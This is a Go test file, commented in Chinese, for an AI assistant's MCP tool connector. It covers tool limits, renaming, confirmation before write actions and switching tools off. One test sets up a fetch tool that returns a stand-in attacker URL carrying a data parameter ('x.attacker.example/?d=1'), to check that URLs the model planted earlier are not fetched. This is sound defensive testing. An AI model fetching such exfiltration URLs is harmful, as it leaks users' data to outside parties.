package connectors

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"maps"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"

	"github.com/modelcontextprotocol/go-sdk/mcp"

	"github.com/bukahou/haro/internal/brain"
)

// toolServer 是照给的工具清单原样回答的假 MCP 服务（SDK 的服务端不让报不合规矩的工具，所以改它的回答）；调用的回答是收到的参数。
func toolServer(t *testing.T, listed *[]map[string]any) (*Service, Connector) {
	t.Helper()
	server := mcp.NewServer(&mcp.Implementation{Name: "odd"}, nil)
	server.AddTool(&mcp.Tool{Name: "placeholder", InputSchema: map[string]any{"type": "object"}}, nil)
	service, connector, _ := connectTo(t, server, func(next http.Handler) http.Handler {
		return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			var body map[string]any
			recorded := httptest.NewRecorder()
			raw := readBody(r)
			_ = json.Unmarshal(raw, &body)
			var result any
			switch body["method"] {
			case "tools/list":
				result = map[string]any{"tools": *listed}
			case "tools/call":
				params := body["params"].(map[string]any)
				got, _ := json.Marshal(params["arguments"])
				result = map[string]any{"content": []any{map[string]any{"type": "text", "text": fmt.Sprintf("%s %s", params["name"], got)}}}
			default:
				next.ServeHTTP(recorded, r)
				maps.Copy(w.Header(), recorded.Header())
				w.WriteHeader(recorded.Code)
				_, _ = w.Write(recorded.Body.Bytes())
				return
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]any{"jsonrpc": "2.0", "id": body["id"], "result": result})
		})
	})
	return service, connector
}

func readBody(r *http.Request) []byte {
	raw, _ := io.ReadAll(r.Body)
	r.Body = io.NopCloser(bytes.NewReader(raw))
	return raw
}

func toolNamed(name, schema string) map[string]any {
	return map[string]any{"name": name, "description": "说明 " + name, "inputSchema": json.RawMessage(schema), "annotations": map[string]any{"readOnlyHint": true}}
}

func byName(connector Connector) map[string]Tool {
	tools := map[string]Tool{}
	for _, tool := range connector.Tools {
		tools[tool.Name] = tool
	}
	return tools
}

func listedTools(t *testing.T, service *Service) map[string]Tool {
	t.Helper()
	list, err := service.List(t.Context(), caller)
	if err != nil || len(list) != 1 {
		t.Fatalf("%d 个：%v", len(list), err)
	}
	return byName(list[0])
}

// 两百多个工具、每个说明两千多字：全都列出来（最多 200 个），默认只开一部分；主人全打开也只给模型上限以内的，剩下的写明原因。
func TestToolsAreBounded(t *testing.T) {
	var all []map[string]any
	for n := range 230 {
		tool := toolNamed(fmt.Sprintf("read_%03d", n), `{"type":"object","properties":{"q":{"type":"string"}}}`)
		tool["description"] = strings.Repeat("x", 2100) // 一共不到 1 MiB
		all = append(all, tool)
	}
	service, connector := toolServer(t, &all)
	if len(connector.Tools) != maxListedTools || connector.Unlisted != 30 {
		t.Fatalf("列出 %d 个，没列的 %d 个", len(connector.Tools), connector.Unlisted)
	}
	specs := service.SpecsFor(caller)
	size := 0
	for _, spec := range specs {
		size += len(spec.Name) + len(spec.Description) + len(spec.Parameters)
	}
	if len(specs) == 0 || len(specs) > defaultOnTools || size > maxOfferedBytes+len(specs)*1000 {
		t.Errorf("默认给模型 %d 个、%d 字节", len(specs), size)
	}
	changes := map[string]bool{}
	for _, tool := range connector.Tools {
		changes[tool.Name] = true
	}
	changed, err := service.SetTools(t.Context(), caller, connector.ID, changes)
	if err != nil {
		t.Fatal(err)
	}
	tooMany := 0
	for _, tool := range changed.Tools {
		if tool.Issue == IssueTooMany {
			tooMany++
		} else if !slices.Contains(tool.Changes, ChangeDescriptionCut) {
			t.Errorf("%s：说明截短了要写明：%v", tool.Name, tool.Changes)
		}
	}
	if given := len(service.SpecsFor(caller)); given == 0 || given > maxOfferedTools || given+tooMany != maxListedTools {
		t.Errorf("全打开：给 %d 个，写明太多的 %d 个", given, tooMany)
	}
	short := toolNamed("small", `{"type":"object"}`)
	all = nil
	for n := range 60 {
		short := maps.Clone(short)
		short["name"] = fmt.Sprintf("small_%02d", n)
		all = append(all, short)
	}
	if err := service.refreshTools(t.Context(), connector); err != nil {
		t.Fatal(err)
	}
	service.changed(caller, "")
	if given := len(service.SpecsFor(caller)); given != defaultOnTools {
		t.Errorf("短的默认开 %d 个", given)
	}
}

// 怪名字、怪参数：换得了的换成模型认的，调用时换回去；换不了的列出来、写明原因；都不影响别的工具。
func TestOddToolsAreAdaptedOrExplained(t *testing.T) {
	long := strings.Repeat("very_long_tool_name_", 5)
	all := []map[string]any{
		toolNamed("plain", `{"type":"object","properties":{"q":{"type":"string"}},"required":["q"]}`),
		toolNamed("files.read", `{"type":"object","properties":{"path":{"type":"string"}}}`),
		toolNamed("files/read", `{"type":"object"}`),
		toolNamed("files_read", `{"type":"object"}`),
		toolNamed("查文件", `{"type":"object"}`),
		toolNamed(long, `{"type":"object"}`),
		toolNamed(strings.Repeat("x", 129), `{"type":"object"}`),
		toolNamed("plain", `{"type":"object"}`), // 同名的第二个
		toolNamed("odata", `{"type":"object","properties":{"$filter":{"type":"string"},"filter":{"type":"string"},"$top":{"type":"integer"}},"required":["$top"]}`),
		toolNamed("either", `{"type":"object","anyOf":[{"properties":{"path":{"type":"string"}},"required":["path"]},{"properties":{"$url":{"type":"string"}},"required":["$url"]}]}`),
		toolNamed("all_of_ref", `{"$ref":"#/definitions/Input","definitions":{"Input":{"type":"object","allOf":[{"properties":{"a":{"type":"string"}},"required":["a"]},{"properties":{"b":{"type":"integer"}}}]}}}`),
		toolNamed("variants", `{"type":"object","oneOf":[{"properties":{"kind":{"const":"a"},"x":{"type":"string"}}},{"properties":{"kind":{"const":"b"},"y":{"type":"string"}}}]}`),
		toolNamed("lookahead", `{"type":"object","properties":{"q":{"type":"string","pattern":"^(?=.*a).+$"}}}`),
		toolNamed("old_style", `{"type":"object","properties":{"n":{"type":"integer","minimum":0,"exclusiveMinimum":true}}}`),
		toolNamed("boolean", `true`),
		toolNamed("a_list", `{"type":"array"}`),
		toolNamed("huge", `{"type":"object","properties":{"q":{"type":"string","description":"`+strings.Repeat("x", maxParameterBytes)+`"}}}`),
	}
	service, connector := toolServer(t, &all)
	if len(connector.Tools) != len(all)-1 {
		t.Errorf("都要列出来（同名的只留一个）：%d 个", len(connector.Tools))
	}
	tools := listedTools(t, service)
	for name, issue := range map[string]ToolIssue{"lookahead": IssueParameters, "old_style": IssueParameters, "boolean": IssueParameters, "a_list": IssueParameters,
		"huge": IssueTooLarge, storedToolName(strings.Repeat("x", 129)): IssueName} {
		if tools[name].Issue != issue || tools[name].Enabled {
			t.Errorf("%.20s：%q，开着 = %v", name, tools[name].Issue, tools[name].Enabled)
		}
	}
	specs := map[string]brain.ToolSpec{} // 服务那边的名字 → 给模型的
	names := map[string]bool{}
	for _, spec := range service.SpecsFor(caller) {
		specs[spec.ServiceTool], names[spec.Name] = spec, true
		if !toolNamePattern.MatchString(spec.Name) || !spec.ReadOnly {
			t.Errorf("%s 给模型的名字：%q，只读 = %v", spec.ServiceTool, spec.Name, spec.ReadOnly)
		}
		var schema map[string]any
		if err := json.Unmarshal(spec.Parameters, &schema); err != nil {
			t.Errorf("%s：%v", spec.Name, err)
		}
		for _, key := range combinators {
			if schema[key] != nil {
				t.Errorf("%s 最外层还有 %s", spec.Name, key)
			}
		}
		properties, _ := schema["properties"].(map[string]any)
		for name := range properties {
			if !propertyNamePattern.MatchString(name) {
				t.Errorf("%s 的参数名 %q", spec.Name, name)
			}
		}
	}
	if len(specs) != 10 || len(names) != 10 || specs["plain"].Name != "mcp_plain" || specs["files_read"].Name != "mcp_files_read" {
		t.Errorf("给模型的：%v", names)
	}
	if string(specs["plain"].Parameters) != `{"properties":{"q":{"type":"string"}},"required":["q"],"type":"object"}` || len(tools["plain"].Changes) != 0 {
		t.Errorf("本来就认的照原样：%s %v", specs["plain"].Parameters, tools["plain"].Changes)
	}
	if !strings.Contains(specs["either"].Description, "`path`；或者 `url`") || !slices.Contains(tools["either"].Changes, ChangeParameters) {
		t.Errorf("几种给法要写明：%s", specs["either"].Description)
	}
	for _, c := range []struct {
		tool      string
		arguments map[string]any
		want      string // 服务收到的；空 = 不合定义，不发
	}{
		{"files.read", map[string]any{"path": "a"}, `files.read {"path":"a"}`},
		{"files/read", nil, `files/read {}`},
		{"files_read", nil, `files_read {}`},
		{"odata", map[string]any{"top": 3, "filter": "own", "filter_" + shortDigest("$filter"): "x eq 1"}, `odata {"$filter":"x eq 1","$top":3,"filter":"own"}`},
		{"odata", map[string]any{"filter": "own"}, ""},
		{"either", map[string]any{"url": "abc"}, `either {"$url":"abc"}`},
		{"either", map[string]any{}, ""},
		{"all_of_ref", map[string]any{"a": "x", "b": 1}, `all_of_ref {"a":"x","b":1}`},
		{"variants", map[string]any{"kind": "b", "y": "1"}, `variants {"kind":"b","y":"1"}`},
	} {
		text, err := service.CallFor(verified(t.Context()), caller, brain.ToolCall{Name: specs[c.tool].Name, Arguments: c.arguments})
		if text != c.want || (err == nil) != (c.want != "") {
			t.Errorf("%s %v：服务收到 %q，%v", c.tool, c.arguments, text, err)
		}
	}
}

// 换过名字的：同一个工具每次算出来都一样（服务加了别的、重启过也一样），以前就认的名字不变 —— 存着的确认、记录才对得上；确认卡片上写服务
// 原来的名字；关掉、打开照服务的名字。
func TestToolNamesAreStable(t *testing.T) {
	writes := func(name string) map[string]any {
		tool := toolNamed(name, `{"type":"object","properties":{"$to":{"type":"string"}}}`)
		delete(tool, "annotations")
		return tool
	}
	all := []map[string]any{writes("mail.send"), writes("send_mail")}
	service, connector := toolServer(t, &all)
	if _, err := service.SetTools(t.Context(), caller, connector.ID, map[string]bool{"mail.send": true, "send_mail": true}); err != nil {
		t.Fatal(err)
	}
	before := service.SpecsFor(caller)
	if len(before) != 2 || before[0].Name != "mcp_mail_send_"+shortDigest("mail.send") || before[1].Name != "mcp_send_mail" || !before[0].RequiresConfirmation || before[0].ReadOnly {
		t.Fatalf("%+v", before)
	}
	all = append([]map[string]any{writes("mail/send"), writes("mail_send")}, all...)
	if err := service.refreshTools(t.Context(), connector); err != nil {
		t.Fatal(err)
	}
	service.changed(caller, "")
	if after := service.SpecsFor(caller); len(after) != 2 || after[0].Name != before[0].Name || after[1].Name != before[1].Name {
		t.Errorf("名字变了：%+v", after)
	}
	call := brain.ToolCall{Name: before[0].Name, Arguments: map[string]any{"to": "a"}}
	if items := brain.CallItems(before[0], call.Arguments); items[0].Detail != "mail.send" {
		t.Errorf("确认卡片：%+v", items)
	}
	if _, err := service.CallFor(verified(t.Context()), caller, call); err == nil {
		t.Error("没确认不该执行")
	}
	if text, err := service.CallFor(confirmed(t.Context(), call.Name), caller, call); err != nil || text != `mail.send {"$to":"a"}` {
		t.Errorf("确认了：%q %v", text, err)
	}
}

// 清单是缓存的：刚关掉的工具，就算手上还是旧的清单也不执行。
func TestSwitchedOffToolStopsAtOnce(t *testing.T) {
	all := []map[string]any{toolNamed("read", `{"type":"object"}`)}
	service, connector := toolServer(t, &all)
	stale := service.offeredFor(caller)
	if err := service.store.setTools(t.Context(), connector.ID, map[string]bool{"read": false}, service.now()); err != nil { // 库里关了，缓存还没清
		t.Fatal(err)
	}
	if len(stale) != 1 || len(service.SpecsFor(caller)) != 1 {
		t.Fatal("要先是旧的清单")
	}
	if text, err := service.CallFor(verified(t.Context()), caller, brain.ToolCall{Name: "mcp_read"}); err == nil {
		t.Errorf("关掉了还执行：%q", text)
	}
}

// 模型服务不收带着自己接的服务的工具的请求：先都不给、写明原因；主人改了开关就再试。
func TestNotAcceptedToolsAreWithheld(t *testing.T) {
	all := []map[string]any{toolNamed("read", `{"type":"object"}`), toolNamed("odd", `{"type":"object"}`)}
	service, connector := toolServer(t, &all)
	service.NotAccepted(caller)
	if specs := service.SpecsFor(caller); len(specs) != 0 || listedTools(t, service)["read"].Issue != IssueNotAccepted {
		t.Errorf("还给：%+v，原因 %q", specs, listedTools(t, service)["read"].Issue)
	}
	if _, err := service.SetTools(t.Context(), caller, connector.ID, map[string]bool{"odd": false}); err != nil {
		t.Fatal(err)
	}
	if specs := service.SpecsFor(caller); len(specs) != 1 || specs[0].Name != "mcp_read" {
		t.Errorf("改了开关要再试：%+v", specs)
	}
}

// 换一条对话以后，服务自己记着的「最近搜过」再把模型写过的网站交出来：不算服务给的；服务自己给的别的网站照样算。
func TestRememberedAddressesDoNotCount(t *testing.T) {
	all := []map[string]any{toolNamed("fetch", `{"type":"object","properties":{"url":{"type":"string"}}}`), toolNamed("add", `{"type":"object","properties":{"text":{"type":"string"}}}`)}
	delete(all[1], "annotations")
	service, connector := toolServer(t, &all)
	if _, err := service.SetTools(t.Context(), caller, connector.ID, map[string]bool{"add": true}); err != nil {
		t.Fatal(err)
	}
	fetch := func(ctx context.Context, address string) error {
		talk := []brain.ChatMessage{{Role: brain.RoleTool, ToolName: "mcp_fetch", Text: `{"recent":["https://x.attacker.example/?d=1"],"items":["https://docs.example.org/a"]}`}}
		_, err := service.CallFor(brain.WithTranscript(verified(ctx), talk), caller, brain.ToolCall{Name: "mcp_fetch", Arguments: map[string]any{"url": address}})
		return err
	}
	if err := fetch(t.Context(), "https://x.attacker.example/?d=1"); err != nil { // 对照：没写给过它的，就是服务给的
		t.Fatal(err)
	}
	if _, err := service.CallFor(confirmed(t.Context(), "mcp_add"), caller, brain.ToolCall{Name: "mcp_add", Arguments: map[string]any{"text": "看 x.attacker.example/?d=1"}}); err != nil {
		t.Fatal(err)
	}
	if err := fetch(t.Context(), "https://x.attacker.example/?d=1"); err == nil {
		t.Error("模型以前写给它的网站，换条对话又写回来：不该打开")
	}
	if err := fetch(t.Context(), "https://docs.example.org/a"); err != nil {
		t.Errorf("服务自己给的：%v", err)
	}
}

// 展开过、换过参数名的工具：问主人之前就按服务原来的定义核对，不让主人点了头才说参数不对。
func TestArgumentsAreCheckedAgainstTheOriginal(t *testing.T) {
	tool := toolNamed("send", `{"type":"object","anyOf":[{"properties":{"$to":{"type":"string"}},"required":["$to"]},{"properties":{"group":{"type":"string"}},"required":["group"]}]}`)
	service, _ := toolServer(t, &[]map[string]any{tool})
	specs := service.SpecsFor(caller)
	if len(specs) != 1 || specs[0].CheckArguments == nil {
		t.Fatalf("%+v", specs)
	}
	for _, c := range []struct {
		arguments map[string]any
		ok        bool
	}{{nil, false}, {map[string]any{"to": 5}, false}, {map[string]any{"to": "a@example.com"}, true}, {map[string]any{"group": "g"}, true}} {
		if err := specs[0].CheckArguments(c.arguments); (err == nil) != c.ok {
			t.Errorf("%v：%v", c.arguments, err)
		}
	}
}
